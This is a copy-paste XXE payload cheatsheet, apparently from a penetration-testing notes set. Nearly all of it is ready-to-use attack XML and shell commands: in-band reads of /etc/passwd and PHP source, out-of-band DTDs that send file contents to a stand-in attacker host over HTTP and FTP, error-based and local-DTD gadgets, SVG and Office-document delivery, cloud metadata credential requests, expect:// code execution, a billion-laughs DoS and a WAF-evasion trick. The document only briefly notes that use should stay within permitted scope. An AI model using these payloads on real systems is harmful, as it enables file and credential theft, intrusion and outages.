# Payloads & Cheatsheet (copy-paste)

Scoped, copy-paste payloads. Replace `‹YOUR-HOST›` with infrastructure you own,
`‹FILE›` with your target path, and prove with `/etc/hostname` before anything
multi-line. These are the workhorses; the full enumerated set is in `03`.

---

## Classic in-band read

```xml
<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<r>&xxe;</r>
```

```xml
<!-- Windows -->
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///c:/windows/win.ini"> ]>
<r>&xxe;</r>
```

```xml
<!-- source/binary-safe (PHP): base64 -->
<!DOCTYPE r [ <!ENTITY xxe SYSTEM
  "php://filter/convert.base64-encode/resource=/var/www/html/config.php"> ]>
<r>&xxe;</r>
```

## OOB detection pings

```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://‹YOUR-ID›.‹COLLAB›/g"> ]>
<foo>&xxe;</foo>
```
```xml
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://‹YOUR-ID›.‹COLLAB›/p"> %xxe; ]>
```

## OOB exfil — the DTD pair ★

**Target payload:**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://‹YOUR-HOST›/x.dtd"> %xxe; ]>
<foo>bar</foo>
```

**`x.dtd` — HTTP exfil (single-line files):**
```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://‹YOUR-HOST›/?d=%file;'>">
%eval;
%exfil;
```

**`x.dtd` — php://filter base64 (source/binary, PHP):**
```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://‹YOUR-HOST›/?d=%file;'>">
%eval;
%exfil;
```

**`x.dtd` — FTP exfil (multi-line/newlines):**
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'ftp://‹YOUR-HOST›:2121/%file;'>">
%eval;
%exfil;
```

## Error-based (parser errors returned)

**Hosted `error.dtd`:**
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```
**Target payload:**
```xml
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://‹YOUR-HOST›/error.dtd"> %xxe; ]>
<foo>bar</foo>
```

## Local-DTD gadget (no OOB, errors returned) ★

```xml
<?xml version="1.0"?>
<!DOCTYPE r [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/xml/fontconfig/fonts.dtd">
  <!ENTITY % constant 'aaa)>
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
    &#x25;eval;
    &#x25;error;
    <!ELEMENT aa (bb'>
  %local_dtd;
]>
<r>x</r>
```
(Windows: swap to `C:/Windows/System32/wbem/xml/cim20.dtd` + `%SuperClass`; see `05`.)

## XInclude (no DOCTYPE possible)

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```
```xml
<!-- base64 a source file via php filter through XInclude -->
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text"
    href="php://filter/convert.base64-encode/resource=/etc/passwd"/>
</foo>
```

## SVG upload

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<svg xmlns="http://www.w3.org/2000/svg" width="300" height="60">
  <text x="0" y="20">&xxe;</text>
</svg>
```
```xml
<!-- SVG OOB when the text doesn't render -->
<svg xmlns="http://www.w3.org/2000/svg">
<!DOCTYPE svg [<!ENTITY % d SYSTEM "http://‹YOUR-HOST›/x.dtd">%d;]></svg>
```

## DOCX / XLSX / PPTX (build it)

```bash
# DOCX: inject into word/document.xml, repack with zip (NOT 7z)
mkdir x && cd x && unzip -q ../template.docx
sed -i '1a <!DOCTYPE r [<!ENTITY % d SYSTEM "http://‹YOUR-HOST›/x.dtd">%d;]>' word/document.xml
zip -q -r -X ../evil.docx .          # XLSX: xl/workbook.xml · PPTX: ppt/presentation.xml
```

## SOAP / XML-RPC / SAML

```xml
<!-- SOAP -->
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
  <soap:Body><q>&xxe;</q></soap:Body></soap:Envelope>
```
```xml
<!-- XML-RPC -->
<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<methodCall><methodName>x</methodName>
 <params><param><value><string>&xxe;</string></value></param></params></methodCall>
```
```xml
<!-- SAML (goes inside the base64'd SAMLResponse) -->
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol">
  <!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
  <saml:Issuer xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">&xxe;</saml:Issuer>
</samlp:Response>
```

## JSON → XML Content-Type switch

```http
POST /api/thing HTTP/1.1
Host: ‹target›
Content-Type: application/xml

<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<r><q>&xxe;</q></r>
```

## SSRF / cloud metadata

```xml
<!DOCTYPE r [ <!ENTITY xxe SYSTEM
  "http://169.254.169.254/latest/meta-data/iam/security-credentials/"> ]>
<r>&xxe;</r>
```

## RCE wrappers (lab / permitted only)

```xml
<!-- PHP expect -->
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "expect://id"> ]><r>&xxe;</r>
```
```xml
<!-- Java jar staging -->
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "jar:http://‹YOUR-HOST›/evil.zip!/x"> ]><r>&xxe;</r>
```

## DoS (lab only)

```xml
<!DOCTYPE l [
  <!ENTITY a "aaaaaaaaaa">
  <!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">
  <!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">
  <!ENTITY d "&c;&c;&c;&c;&c;&c;&c;&c;&c;&c;"> ]>
<l>&d;</l>
```

## Encoding bypass

```bash
iconv -f UTF-8 -t UTF-16BE payload.xml > payload-utf16.xml   # send raw; beats UTF-8 WAF sigs
```

## Quick listeners

```bash
python3 -m http.server 80           # serve x.dtd + log HTTP exfil (?d=...)
# FTP exfil: use xxeftp / xxeserv / lc/230-OOB  (captures multi-line data)
interactsh-client                   # DNS+HTTP OAST for detection
# decode received base64 exfil:
echo '‹B64›' | base64 -d
```

> Replace callbacks with your own host, keep reads to proof files, and don't run the
> DoS/RCE payloads outside a lab or an explicitly permitted scope.
